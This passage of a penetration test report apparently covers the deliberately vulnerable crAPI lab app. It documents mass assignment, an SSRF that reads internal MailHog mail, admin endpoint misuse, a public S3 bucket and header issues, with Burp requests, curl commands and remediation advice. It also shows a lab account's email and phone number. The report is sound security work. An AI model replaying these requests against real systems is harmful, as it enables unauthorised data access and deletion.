    "id":11,
    "user":{
      "email":"rahul.bastia00@gmail.com",
      "number":"6371480952"
    },
    "product":{
      "id":2,
      "name":"Wheel",
      "price":"10.00",
      "image_url":"images/wheel.svg"
    },
    "quantity":1,
    "status":"returned",
    "transaction_id":"597309e9-baaf-416c-81eb-394bd56c4bb2",
    "created_on":"2026-11-27T13:10:08.936645"
  }
}
```

<br />

![Burp Suite Repeater Mass Assignment Request](../evidence/02-findings/finding-03-mass-assignment-burp-request.png)

<br />

![Shop UI Available Balance Restored to $40](../evidence/02-findings/finding-03-mass-assignment-balance-refund.png)

</details>

- **Remediation Recommendation**: Restrict user-modifiable properties on `PUT /workshop/api/shop/orders/{orderId}` using strict input schemas/DTOs that explicitly reject server-managed attributes (`status`, `price`, `transaction_id`, `user`). Implement order returns exclusively through a dedicated, server-validated return workflow that enforces role-based authorization, valid state-machine transitions, and idempotent refund accounting.

---

<div align="left">

#### `[CRAPI-004]` Full-Read Server-Side Request Forgery (SSRF) in Mechanic Contact API

<table>
  <tbody>
    <tr>
      <td><strong>Severity</strong></td>
      <td><img src="https://img.shields.io/badge/CRITICAL-B91C1C?style=flat-square" alt="CRITICAL" /></td>
      <td><strong>CVSS v3.1 Score</strong></td>
      <td><code>8.6 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N)</code></td>
    </tr>
    <tr>
      <td><strong>OWASP Mapping</strong></td>
      <td><code>OWASP API7:2023 — Server Side Request Forgery</code></td>
      <td><strong>MITRE CWE</strong></td>
      <td><code>CWE-918 (Server-Side Request Forgery)</code></td>
    </tr>
    <tr>
      <td><strong>Affected Component</strong></td>
      <td><code>crapi-workshop</code> (proxied via <code>crapi-web</code>)</td>
      <td><strong>Affected Endpoint</strong></td>
      <td><code>POST /workshop/api/merchant/contact_mechanic</code> (<code>mechanic_api</code> parameter)</td>
    </tr>
  </tbody>
</table>

</div>

- **Description**: The mechanic contact endpoint accepts an arbitrary client-supplied URL in the `mechanic_api` JSON parameter, performs a server-side HTTP request to that target from within the internal container network, and reflects the complete HTTP response body back to the caller inside the `response_from_mechanic_api` JSON property. No URL allowlist, scheme restriction, or private/internal network egress block is enforced.
- **Business & Security Impact**: By targeting the internal Docker service hostname `http://mailhog:8025/api/v2/messages`, an authenticated attacker reads internal MailHog email queues across the isolated container network—exposing internal container hostnames (`ff58c60e484b`, `mailhog.example`), sender/recipient email addresses, and customer onboarding credentials including vehicle VIN (`93ZKH30XYPM59ZLW7`) and 4-digit registration Pincode (`0200`). In cloud-hosted environments, full-read SSRF enables direct retrieval of cloud instance metadata endpoints (e.g., `169.254.169.254`) and IAM credentials.
- **Steps to Reproduce**:
  1. Authenticate as a standard customer and intercept or craft a `POST /workshop/api/merchant/contact_mechanic` request in Burp Suite Repeater.
  2. Replace the `mechanic_api` JSON value with an internal service URI (`"http://mailhog:8025/api/v2/messages"`).
  3. Submit the request and inspect `response_from_mechanic_api` in the `HTTP/1.1 200 OK` response to retrieve internal email contents, container hostnames, VIN, and Pincode values.

<details>
<summary><strong>Proof of Concept &amp; Evidence:</strong> Burp Suite Repeater SSRF Request/Response &amp; Screenshots (<code>finding-04-ssrf-mailhog-01.png</code>, <code>finding-04-ssrf-mailhog-02.png</code>, <code>finding-04-ssrf-mailhog-03.png</code>)</summary>

**HTTP Request (Burp Suite Repeater — JWT redacted):**

```http
POST /workshop/api/merchant/contact_mechanic HTTP/1.1
Host: localhost:8888
Authorization: Bearer <REDACTED_JWT>
Content-Type: application/json
Content-Length: 187

{
    "mechanic_code":"TRAC_JHN",
    "problem_details":"hiii",
    "vin":"93ZKH30XYPM59ZLW7",
    "mechanic_api":"http://mailhog:8025/api/v2/messages",
    "repeat_request_if_failed":false,
    "number_of_repeats":1
}
```

**Observed HTTP Response Excerpt (`200 OK` — Full-Read Internal MailHog Response):**

```json
{
    "response_from_mechanic_api": {
        "total": 1,
        "count": 1,
        "start": 0,
        "items": [
            {
                "ID": "N7_MqQG7EsBW2pG-VknjrsxcHaUYYYHhGYHx2VOBOjU=@mailhog.example",
                "From": { "Mailbox": "no-reply", "Domain": "example.com" },
                "To": [ { "Mailbox": "rahul.bastia00", "Domain": "gmail.com" } ],
                "Content": {
                    "Headers": {
                        "Received": [ "from ff58c60e484b by mailhog.example (MailHog)..." ],
                        "Subject": [ "Welcome to crAPI" ]
                    }
                },
                "Created": "2026-11-27T03:45:43.133Z",
                "Raw": {
                    "Data": "...VIN: 93ZKH30XYPM59ZLW7 ... Pincode: 0200...",
                    "Helo": "ff58c60e484b"
                }
            }
        ]
    },
    "status": 200
}
```

<br />

![Burp Suite Repeater SSRF Request and MailHog Header Response](../evidence/02-findings/finding-04-ssrf-mailhog-01.png)

<br />

![Burp Suite Repeater SSRF Internal MailHog Metadata Excerpt](../evidence/02-findings/finding-04-ssrf-mailhog-02.png)

<br />

![Burp Suite Repeater SSRF Exposing Customer VIN and Pincode](../evidence/02-findings/finding-04-ssrf-mailhog-03.png)

</details>

- **Remediation Recommendation**: Remove the client-supplied `mechanic_api` URL parameter and resolve approved mechanic webhook destinations strictly server-side from a trusted database lookup keyed by `mechanic_code`. Where outbound URL resolution is unavoidable, enforce strict scheme (`https://` only) and domain allowlisting, resolve DNS prior to connection to block RFC 1918, loopback, link-local (`169.254.0.0/16`), and internal service hostnames, disable HTTP redirects, and avoid reflecting raw upstream response bodies to clients.

---

<div align="left">

#### `[CRAPI-005]` Broken Function Level Authorization (BFLA) on Admin Video Deletion Endpoint

<table>
  <tbody>
    <tr>
      <td><strong>Severity</strong></td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><strong>CVSS v3.1 Score</strong></td>
      <td><code>7.5 (AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H)</code></td>
    </tr>
    <tr>
      <td><strong>OWASP Mapping</strong></td>
      <td><code>OWASP API5:2023 — Broken Function Level Authorization</code></td>
      <td><strong>MITRE CWE</strong></td>
      <td><code>CWE-285 (Improper Authorization)</code></td>
    </tr>
    <tr>
      <td><strong>Affected Component</strong></td>
      <td><code>crapi-identity</code> (proxied via <code>crapi-web</code>)</td>
      <td><strong>Affected Endpoint</strong></td>
      <td><code>DELETE /identity/api/v2/admin/videos/{videoId}</code></td>
    </tr>
  </tbody>
</table>

</div>

- **Description**: Privileged administrative routes under `/identity/api/v2/admin/` validate only that the caller presents a valid, non-expired JWT Bearer token without verifying administrative privilege claims (`role == "admin"`). Consequently, any authenticated standard customer account (`"role": "user"`) can invoke administrative endpoints directly.
- **Business & Security Impact**: Sending a `DELETE` request to `/identity/api/v2/admin/videos/1` using a standard customer JWT succeeded with `HTTP/1.1 200` (`"User video deleted successfully."`), allowing unprivileged users to arbitrarily delete other customers' uploaded vehicle inspection/media records and compromise platform data integrity and availability.
- **Steps to Reproduce**:
  1. Authenticate as a standard customer account (`"role": "user"`) and capture the Bearer JWT.
  2. Issue `DELETE /identity/api/v2/admin/videos/1` via Burp Suite Repeater using the standard user's `Authorization: Bearer` header.
  3. Observe `HTTP/1.1 200` with response body `{"message":"User video deleted successfully.","status":200}`.

<details>
<summary><strong>Proof of Concept &amp; Evidence:</strong> Burp Suite Repeater Request/Response &amp; Screenshot (<code>finding-05-bfla-admin-video-delete.png</code>)</summary>

**HTTP Request (Burp Suite Repeater — Standard `"role": "user"` JWT redacted):**

```http
DELETE /identity/api/v2/admin/videos/1 HTTP/1.1
Host: localhost:8888
Authorization: Bearer <REDACTED_USER_JWT>
```

**Observed HTTP Response (`200 OK`):**

```http
HTTP/1.1 200
Server: openresty/1.27.1.2
Date: Fri, 27 Nov 2026 13:45:44 GMT
Content-Type: application/json
X-Frame-Options: DENY
Content-Length: 59

{
  "message":"User video deleted successfully.",
  "status":200
}
```

<br />

![Burp Suite Repeater BFLA Admin Video Deletion](../evidence/02-findings/finding-05-bfla-admin-video-delete.png)

</details>

- **Remediation Recommendation**: Implement centralized role-based access control (RBAC) authorization middleware across all `/identity/api/v2/admin/*` routes (and corresponding administrative routes in peer microservices) that explicitly requires verified administrative role claims (`role == "admin"`) prior to executing any handler logic, denying non-administrative principals with `HTTP 403 Forbidden`. Add automated authorization integration tests covering all privileged endpoints with standard user tokens.

---

<div align="left">

#### `[CRAPI-006]` Missing HTTP Security Headers (CSP, X-Frame-Options, X-Content-Type-Options)

<table>
  <tbody>
    <tr>
      <td><strong>Severity</strong></td>
      <td><img src="https://img.shields.io/badge/MEDIUM-D97706?style=flat-square" alt="MEDIUM" /></td>
      <td><strong>CVSS v3.1 Score</strong></td>
      <td><code>5.4 (AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N)</code></td>
    </tr>
    <tr>
      <td><strong>OWASP Mapping</strong></td>
      <td><code>OWASP A05:2021 — Security Misconfiguration</code></td>
      <td><strong>MITRE CWE</strong></td>
      <td><code>CWE-693 (Protection Mechanism Failure) &amp; CWE-1021 (Improper Restriction of Rendered UI Layers or Frames)</code></td>
    </tr>
    <tr>
      <td><strong>Affected Component</strong></td>
      <td><code>crapi-web</code> (OpenResty Reverse Proxy &amp; React SPA)</td>
      <td><strong>Affected Endpoint</strong></td>
      <td><code>GET http://localhost:8888/</code> and static frontend assets</td>
    </tr>
  </tbody>
</table>

</div>

- **Description & Impact**: Automated DAST analysis via OWASP ZAP (`v2.17.0`, generated `2026-11-28 14:54:31`) identified missing `Content-Security-Policy` (CSP), `X-Frame-Options` (`frame-ancestors`), and `X-Content-Type-Options: nosniff` headers across primary web gateway responses (`http://localhost:8888/`, `/sitemap.xml`, `/images/favicon.ico`, `/images/logo192.png`, `/manifest.json`, and `/robots.txt`). Although isolated API responses (such as `DELETE /identity/api/v2/admin/videos/1`) emit `X-Frame-Options: DENY`, omitting these browser-enforced defense-in-depth headers on the primary web gateway and static assets increases susceptibility to clickjacking (UI redressing), MIME-type sniffing, and cross-site script injection if client-side injection vectors emerge.
- **False-Positive Triage & DAST Coverage Note**:
  - **`.env Information Leak` Eliminated as False Positive**: OWASP ZAP (`Plugin ID 40034`) raised a Medium alert for `GET http://localhost:8888/.env` based solely on an `HTTP/1.1 200 OK` status code. Manual verification confirmed this is a **False Positive** caused by the React SPA catch-all fallback routing in OpenResty returning the standard `index.html` shell (`200 OK`, `text/html`) for non-existent paths rather than exposing environment credentials.
  - **Non-Sensitive Frontend Build Artifacts**: Automated alerts for `Timestamp Disclosure - Unix` (`Plugin ID 10096`, values `1540483477` and `1597334677`) and `Information Disclosure - Suspicious Comments` (`Plugin ID 10027`, `\bBUG\b` regex match in `/static/js/main.8c78208c.js`) were manually inspected and confirmed to originate from standard minified React/SVG bundle code rather than sensitive secrets or backend source comments. Informational alerts (`Modern Web Application`, `User Agent Fuzzer`) were likewise verified as non-exploitable telemetry.
  - **Limitation of Unauthenticated DAST vs. Manual API Testing**: OWASP ZAP's unauthenticated spider discovered only **8 `GET` endpoints** (`100% GET`, `83% 4xx` responses) and reported **0 High-severity** alerts. Because unauthenticated DAST crawling cannot supply valid RS256 Bearer JWTs, drive multi-step authenticated SPA workflows, or reason about semantic authorization and server-side state transitions, it completely missed the critical and high-severity API business-logic flaws (`CRAPI-001` through `CRAPI-005`), underscoring the necessity of manual authenticated grey-box testing.
- **Steps to Reproduce**:
  1. Execute an automated OWASP ZAP (`v2.17.0`) baseline/standard scan against `http://localhost:8888` and export the HTML report (`evidence/zap-scan-report.html`).
  2. Inspect HTTP response headers for `GET http://localhost:8888/` and static assets (`/images/favicon.ico`, `/manifest.json`, `/sitemap.xml`) and confirm the absence of `Content-Security-Policy`, `X-Frame-Options`, and `X-Content-Type-Options: nosniff`.
  3. Manually request `GET http://localhost:8888/.env` to verify the SPA HTML fallback (`HTTP/1.1 200 OK` serving `index.html`) and eliminate the automated `.env Information Leak` false positive.

<details>
<summary><strong>Proof of Concept &amp; Evidence:</strong> OWASP ZAP DAST Scan Summary, Alert Triage &amp; Raw HTML Report (<code>finding-06-zap-dast-scan-summary.png</code>, <code>finding-06-zap-dast-alerts-triage.png</code>, <code>zap-scan-report.html</code>)</summary>

**Confirmed ZAP Security Header Alerts (`evidence/zap-scan-report.html`):**

| ZAP Plugin ID | Alert Name | ZAP Risk | Triaged Disposition | Affected Scope |
| :---: | :--- | :---: | :--- | :--- |
| `10038` | Content Security Policy (CSP) Header Not Set | Medium | **Confirmed (`CRAPI-006`)** | `http://localhost:8888`, `/sitemap.xml` |
| `10020` | Missing Anti-clickjacking Header (`X-Frame-Options` / `frame-ancestors`) | Medium | **Confirmed (`CRAPI-006`)** | `http://localhost:8888` |
| `10021` | `X-Content-Type-Options` Header Missing | Low | **Confirmed (`CRAPI-006`)** | Systemic (SPA root &amp; static assets) |
| `40034` | `.env Information Leak` (`http://localhost:8888/.env`) | Medium | **False Positive** (SPA `200 OK` HTML fallback) | `/.env` |
| `10096` / `10027` | `Timestamp Disclosure - Unix` / `Suspicious Comments` | Low / Info | **Triaged — Non-Sensitive** (Minified JS bundle) | `/static/js/main.8c78208c.js` |

<br />

- **Raw Supporting Scan Output:** [zap-scan-report.html](../evidence/zap-scan-report.html)

<br />

![OWASP ZAP DAST Scan Report Summary](../evidence/02-findings/finding-06-zap-dast-scan-summary.png)

<br />

![OWASP ZAP Alerts Table and False-Positive Triage Detail](../evidence/02-findings/finding-06-zap-dast-alerts-triage.png)

</details>

- **Remediation Recommendation**: Configure the OpenResty/Nginx reverse proxy (`crapi-web`) to inject `Content-Security-Policy` (e.g., `default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none';`), `X-Frame-Options: DENY`, and `X-Content-Type-Options: nosniff` across all HTTP responses (including static assets and SPA fallback routes) using `add_header ... always;` directives.

---

<div align="left">

#### `[CRAPI-007]` Web Server Version Disclosure (`openresty/1.27.1.2`)

<table>
  <tbody>
    <tr>
      <td><strong>Severity</strong></td>
      <td><img src="https://img.shields.io/badge/LOW-2563EB?style=flat-square" alt="LOW" /></td>
      <td><strong>CVSS v3.1 Score</strong></td>
      <td><code>3.7 (AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N)</code></td>
    </tr>
    <tr>
      <td><strong>OWASP Mapping</strong></td>
      <td><code>OWASP A05:2021 — Security Misconfiguration</code></td>
      <td><strong>MITRE CWE</strong></td>
      <td><code>CWE-497 (Exposure of Sensitive System Information to an Unauthorized Control Sphere)</code></td>
    </tr>
    <tr>
      <td><strong>Affected Component</strong></td>
      <td><code>crapi-web</code> (OpenResty Reverse Proxy)</td>
      <td><strong>Affected Endpoint</strong></td>
      <td>System-wide HTTP responses (<code>Server</code> response header)</td>
    </tr>
  </tbody>
</table>

</div>

- **Description & Impact**: The reverse proxy exposes its exact software distribution and version (`Server: openresty/1.27.1.2`) in system-wide HTTP responses—confirmed as a systemic alert by OWASP ZAP (`Plugin ID 10036`) across static resources (`/images/favicon.ico`, `/images/logo192.png`, `/manifest.json`, `/robots.txt`, `/sitemap.xml`) as well as authenticated API responses (`CRAPI-003`, `CRAPI-005`). Exposing exact server product and version banners simplifies attacker reconnaissance and enables targeted CVE matching against specific OpenResty/Nginx builds.
- **Steps to Reproduce**:
  1. Issue an HTTP `GET` request to any gateway route or static asset on `http://localhost:8888/` (e.g., `curl -I http://localhost:8888/robots.txt`).
  2. Inspect the `Server` HTTP response header and observe `Server: openresty/1.27.1.2`.

<details>
<summary><strong>Proof of Concept &amp; Evidence:</strong> Observed <code>Server</code> Response Header &amp; ZAP Plugin ID <code>10036</code> (<code>zap-scan-report.html</code>)</summary>

**Observed HTTP Response Header (`Server: openresty/1.27.1.2`):**

```http
HTTP/1.1 200 OK
Server: openresty/1.27.1.2
Content-Type: application/json
```

- **Supporting DAST Evidence:** Systemic alert (`Plugin ID 10036 — Server Leaks Version Information via "Server" HTTP Response Header Field`) documented in [zap-scan-report.html](../evidence/zap-scan-report.html) and [finding-06-zap-dast-alerts-triage.png](../evidence/02-findings/finding-06-zap-dast-alerts-triage.png).

</details>

- **Remediation Recommendation**: Set `server_tokens off;` in the OpenResty/Nginx `http` or `server` configuration block to suppress exact version banners, and optionally remove or normalize the `Server` header using `more_clear_headers Server;` (`headers-more-nginx-module`).

---

<div align="left">

#### `[CRAPI-008]` Unauthenticated Cloud S3 Bucket Object Listing & Arbitrary File Exposure

<table>
  <tbody>
    <tr>
      <td><strong>Severity</strong></td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><strong>CVSS v3.1 Score</strong></td>
      <td><code>7.5 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)</code></td>
    </tr>
    <tr>
      <td><strong>OWASP Mapping</strong></td>
      <td><code>OWASP A01:2021 — Broken Access Control / Cloud Security Misconfiguration</code></td>
      <td><strong>MITRE CWE</strong></td>
      <td><code>CWE-284 (Improper Access Control)</code></td>
    </tr>
    <tr>
      <td><strong>Affected Component</strong></td>
      <td><code>S3-Compatible Object Storage</code> (<code>Server: Silo</code>)</td>
      <td><strong>Affected Resource</strong></td>
      <td><code>GET http://localhost:9000/crapi-vehicle-docs/?list-type=2</code> &amp; <code>GET http://localhost:9000/crapi-vehicle-docs/{objectKey}</code></td>
    </tr>
  </tbody>
</table>

</div>

- **Description**: The vehicle document storage bucket (`crapi-vehicle-docs`) exposed on port `9000/tcp` is configured with an overly permissive anonymous read and list bucket policy. The S3 REST endpoint enforces neither AWS Signature Version 4 (`SigV4`) authentication nor private bucket ACLs on object enumeration (`ListObjectsV2`) or object retrieval (`GetObject`) operations.
- **Business & Security Impact**: Any unauthenticated external actor can enumerate every object key stored inside `crapi-vehicle-docs` via the S3 `ListObjectsV2` XML API (`t2.txt`, `testing.txt`) and directly download stored customer files without credentials or session context. In production deployments storing vehicle registration documents, insurance certificates, or inspection media, unauthenticated bucket listing and public read access result in mass customer PII exposure and regulatory compliance breaches.
- **Steps to Reproduce**:
  1. Query the S3 `ListObjectsV2` endpoint anonymously via `curl -s "http://localhost:9000/crapi-vehicle-docs/?list-type=2"`.
  2. Parse the returned XML `<ListBucketResult>` document to enumerate stored `<Key>` entries (`t2.txt` and `testing.txt`).
  3. Retrieve an enumerated object directly without authentication headers using `curl -i -s "http://localhost:9000/crapi-vehicle-docs/testing.txt"` and observe `HTTP/1.1 200 OK` returning the full file body (`227,232` bytes).

<details>
<summary><strong>Proof of Concept &amp; Evidence:</strong> Unauthenticated S3 <code>ListObjectsV2</code> &amp; <code>GetObject</code> <code>curl</code> Output &amp; Screenshot (<code>finding-08-s3-public-bucket-exposure.png</code>)</summary>

**Unauthenticated Bucket Enumeration & Object Retrieval:**

```bash
curl -s "http://localhost:9000/crapi-vehicle-docs/?list-type=2"
curl -i -s "http://localhost:9000/crapi-vehicle-docs/testing.txt" | head -n 25
```

**Observed XML Listing &amp; HTTP Response Excerpt:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/">
  <Name>crapi-vehicle-docs</Name>
  <Prefix></Prefix>
  <KeyCount>2</KeyCount>
  <MaxKeys>1000</MaxKeys>
  <IsTruncated>false</IsTruncated>
  <Contents>
    <Key>t2.txt</Key>
    <LastModified>2026-11-28T10:01:16.294Z</LastModified>
    <ETag>"4aa853b662932c0eb7e6ee938916a805"</ETag>
    <Size>262083</Size>
    <StorageClass>STANDARD</StorageClass>
  </Contents>
  <Contents>
    <Key>testing.txt</Key>
    <LastModified>2026-11-28T10:01:16.291Z</LastModified>
    <ETag>"c0494c4c258bb687b640952c944493bb"</ETag>
    <Size>227232</Size>
    <StorageClass>STANDARD</StorageClass>
  </Contents>
</ListBucketResult>
```

```http
HTTP/1.1 200 OK
Accept-Ranges: bytes
Content-Length: 227232
Content-Type: text/plain
ETag: "c0494c4c258bb687b640952c944493bb"
Last-Modified: Sat, 28 Nov 2026 10:01:16 GMT
Server: Silo
X-Amz-Request-Id: 18EC2D63DE72B3BE
Date: Sat, 28 Nov 2026 10:04:18 GMT
```

<br />

![Unauthenticated S3 Bucket Object Listing and File Retrieval](../evidence/02-findings/finding-08-s3-public-bucket-exposure.png)

</details>

- **Remediation Recommendation**: Disable all anonymous/public bucket access (`Block All Public Access` and private bucket ACLs on `crapi-vehicle-docs`), enforce least-privilege IAM bucket policies requiring authenticated SigV4 signed requests from authorized backend service principals only, and mediate customer document downloads through backend API authorization checks that issue short-lived pre-signed URLs (`<= 5 minutes`) after verifying object ownership.

---

<div align="left">

#### `[INFO-001]` Extended 7-Day Unrevokable RS256 JWT Lifetime

<table>
  <tbody>
    <tr>
      <td><strong>Severity</strong></td>
      <td><img src="https://img.shields.io/badge/INFO-4B5563?style=flat-square" alt="INFO" /></td>
      <td><strong>CVSS v3.1 Score</strong></td>
      <td><code>N/A (Informational / Hardening Observation)</code></td>
    </tr>
    <tr>
      <td><strong>OWASP Mapping</strong></td>
      <td><code>OWASP API2:2023 — Broken Authentication</code></td>
      <td><strong>MITRE CWE</strong></td>
      <td><code>CWE-613 (Insufficient Session Expiration)</code></td>
    </tr>
    <tr>
      <td><strong>Affected Component</strong></td>
      <td><code>crapi-identity</code></td>
      <td><strong>Affected Endpoint</strong></td>
      <td>Identity Token Issuance (<code>/identity/api/auth/*</code>)</td>
    </tr>
  </tbody>
</table>

</div>

- **Observation & Security Impact**: Authenticated RS256 JSON Web Tokens issued by the identity service carry a 7-day validity window without server-side session revocation. If an access token is exfiltrated via XSS, client storage exposure, or local interception, an attacker retains valid API access for up to seven days even after user logout or password reset.
- **Remediation Recommendation**: Reduce access-token lifetimes (e.g., 15–30 minutes), pair them with rotating refresh tokens, and enforce server-side token revocation / denylist validation on logout and credential changes.

---

<div align="left">

#### `[INFO-002]` Permissive Wildcard CORS Policy on Workshop API Endpoints

<table>
  <tbody>
    <tr>
      <td><strong>Severity</strong></td>
      <td><img src="https://img.shields.io/badge/INFO-4B5563?style=flat-square" alt="INFO" /></td>
      <td><strong>CVSS v3.1 Score</strong></td>
      <td><code>N/A (Informational / Hardening Observation)</code></td>
    </tr>
    <tr>
      <td><strong>OWASP Mapping</strong></td>
      <td><code>OWASP API8:2023 — Security Misconfiguration</code></td>
      <td><strong>MITRE CWE</strong></td>
      <td><code>CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)</code></td>
    </tr>
    <tr>
      <td><strong>Affected Component</strong></td>
      <td><code>crapi-workshop</code> (proxied via <code>crapi-web</code>)</td>
      <td><strong>Affected Endpoint</strong></td>
      <td><code>/workshop/api/*</code> (<code>access-control-allow-origin: *</code>)</td>
    </tr>
  </tbody>
</table>

</div>

- **Observation & Security Impact**: Responses from `/workshop/api/*` endpoints (observed on `PUT /workshop/api/shop/orders/11` and `POST /workshop/api/merchant/contact_mechanic`) emit the wildcard header `access-control-allow-origin: *` alongside `Vary: origin, Cookie`. While modern browsers block credentialed cookie-based cross-origin reads with `*`, permissive wildcard CORS expands cross-origin exposure for unauthenticated or bearer-header API interactions and violates strict origin-allowlist hardening.
- **Remediation Recommendation**: Replace `access-control-allow-origin: *` with an explicit allowlist of trusted first-party frontend origins and validate `Origin` headers strictly against that list.

---

## 5. Remediation Roadmap

> *Confirmed vulnerabilities and observations from Section 4 are mapped below to prioritized remediation horizons and actionable engineering controls.*

### 5.1 Priority Horizon Summary

<table>
  <thead>
    <tr>
      <th>Priority Horizon</th>
      <th>Target SLA</th>
      <th>Associated Severities</th>
      <th>Finding IDs</th>
      <th>Recommended Engineering Focus</th>
      <th>Verification Status</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Immediate</strong></td>
      <td><code>0–7 Days</code></td>
      <td><img src="https://img.shields.io/badge/CRITICAL-B91C1C?style=flat-square" alt="CRITICAL" /></td>
      <td><code>CRAPI-004</code></td>
      <td>Eliminate client-supplied URL resolution in <code>POST /workshop/api/merchant/contact_mechanic</code> via server-side <code>mechanic_code</code> lookup, enforce strict outbound domain allowlists, and block private/internal network ranges.</td>
      <td>Open — Remediation Pending</td>
    </tr>
    <tr>
      <td><strong>Short-Term</strong></td>
      <td><code>8–30 Days</code></td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><code>CRAPI-002</code>, <code>CRAPI-003</code>, <code>CRAPI-005</code>, <code>CRAPI-008</code></td>
      <td>Block anonymous S3 bucket access on <code>crapi-vehicle-docs</code> and enforce SigV4 IAM policies with pre-signed URLs; enforce server-side object ownership checks (<code>vehicle.owner_id == current_user.id</code>), strict input DTO allowlisting with server-validated order return workflows, and centralized RBAC enforcement (<code>role == "admin"</code>) across all <code>/admin/*</code> routes.</td>
      <td>Open — Remediation Pending</td>
    </tr>
    <tr>
      <td><strong>Medium-Term</strong></td>
      <td><code>31–60 Days</code></td>
      <td><img src="https://img.shields.io/badge/MEDIUM-D97706?style=flat-square" alt="MEDIUM" /></td>
      <td><code>CRAPI-001</code>, <code>CRAPI-006</code></td>
      <td>Enforce strict response DTO / serializer allowlisting on <code>GET /community/api/v2/community/posts/recent</code> so only <code>nickname</code> and <code>profile_pic_url</code> are serialized, and configure OpenResty/Nginx to emit <code>Content-Security-Policy</code>, <code>X-Frame-Options: DENY</code>, and <code>X-Content-Type-Options: nosniff</code> across all responses.</td>
      <td>Open — Remediation Pending</td>
    </tr>
    <tr>
      <td><strong>Long-Term</strong></td>
      <td><code>61–90 Days</code></td>
      <td><img src="https://img.shields.io/badge/LOW%20%2F%20INFO-2563EB?style=flat-square" alt="LOW / INFO" /></td>
      <td><code>CRAPI-007</code>, <code>INFO-001</code>, <code>INFO-002</code></td>
      <td>Enable <code>server_tokens off;</code> in OpenResty/Nginx to suppress version banners, shorten 7-day RS256 JWT lifetime with server-side revocation, replace wildcard CORS (<code>*</code>) with an explicit origin allowlist, and embed API contract/RBAC regression checks in CI/CD.</td>
      <td>Open — Remediation / Advisory</td>
    </tr>
  </tbody>
</table>

### 5.2 Finding-Level Remediation Matrix

<table>
  <thead>
    <tr>
      <th>Finding ID</th>
      <th>Finding Title</th>
      <th>Severity</th>
      <th>Target SLA</th>
      <th>Required Remediation Action</th>
      <th>Status</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>CRAPI-004</code></td>
      <td>Full-Read Server-Side Request Forgery (SSRF) in Mechanic Contact API</td>
      <td><img src="https://img.shields.io/badge/CRITICAL-B91C1C?style=flat-square" alt="CRITICAL" /></td>
      <td><code>0–7 Days</code></td>
      <td>Resolve mechanic webhook URLs server-side via <code>mechanic_code</code> instead of accepting client-supplied <code>mechanic_api</code> URLs, enforce strict domain allowlisting, and block private/internal IP ranges and hostnames.</td>
      <td>Open</td>
    </tr>
    <tr>
      <td><code>CRAPI-002</code></td>
      <td>Broken Object Level Authorization (BOLA / IDOR) in Vehicle Location API</td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><code>8–30 Days</code></td>
      <td>Enforce server-side object ownership validation (<code>vehicle.owner_id == current_user.id</code>) on <code>GET /identity/api/v2/vehicle/{vehicleId}/location</code> before returning telemetry data, and strip redundant owner PII.</td>
      <td>Open</td>
    </tr>
    <tr>
      <td><code>CRAPI-003</code></td>
      <td>Mass Assignment / Order Status Manipulation in Shop Orders API</td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><code>8–30 Days</code></td>
      <td>Restrict user-modifiable fields on <code>PUT /workshop/api/shop/orders/{orderId}</code> using strict input schemas/DTOs and handle order returns exclusively via a dedicated, server-validated return workflow.</td>
      <td>Open</td>
    </tr>
    <tr>
      <td><code>CRAPI-005</code></td>
      <td>Broken Function Level Authorization (BFLA) on Admin Video Deletion Endpoint</td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><code>8–30 Days</code></td>
      <td>Implement centralized RBAC middleware across all <code>/identity/api/v2/admin/*</code> routes requiring verified <code>admin</code> role claims prior to executing destructive operations.</td>
      <td>Open</td>
    </tr>
    <tr>
      <td><code>CRAPI-008</code></td>
      <td>Unauthenticated Cloud S3 Bucket Object Listing &amp; Arbitrary File Exposure</td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><code>0–14 Days (Immediate / Short-Term)</code></td>
      <td>Disable anonymous bucket access (<code>Block All Public Access</code>) on <code>crapi-vehicle-docs</code>, enforce least-privilege IAM SigV4 policies, and serve customer files exclusively via ownership-verified, short-lived pre-signed URLs.</td>
      <td>Open</td>
    </tr>
    <tr>
      <td><code>CRAPI-001</code></td>
      <td>Excessive Data Exposure via Community Posts API</td>
      <td><img src="https://img.shields.io/badge/MEDIUM-D97706?style=flat-square" alt="MEDIUM" /></td>
      <td><code>31–60 Days</code></td>
      <td>Enforce a strict response DTO / serializer on <code>GET /community/api/v2/community/posts/recent</code> so only <code>nickname</code> and <code>profile_pic_url</code> are returned, removing <code>email</code>, <code>authorid</code>, and <code>vehicleid</code>.</td>
      <td>Open</td>
    </tr>
    <tr>
      <td><code>CRAPI-006</code></td>
      <td>Missing HTTP Security Headers (CSP, X-Frame-Options, X-Content-Type-Options)</td>
      <td><img src="https://img.shields.io/badge/MEDIUM-D97706?style=flat-square" alt="MEDIUM" /></td>
      <td><code>31–60 Days</code></td>
      <td>Configure OpenResty/Nginx (<code>crapi-web</code>) to inject <code>Content-Security-Policy</code>, <code>X-Frame-Options: DENY</code>, and <code>X-Content-Type-Options: nosniff</code> across all web gateway and static asset responses.</td>
      <td>Open</td>
    </tr>
    <tr>
      <td><code>CRAPI-007</code></td>
      <td>Web Server Version Disclosure (<code>openresty/1.27.1.2</code>)</td>
      <td><img src="https://img.shields.io/badge/LOW-2563EB?style=flat-square" alt="LOW" /></td>
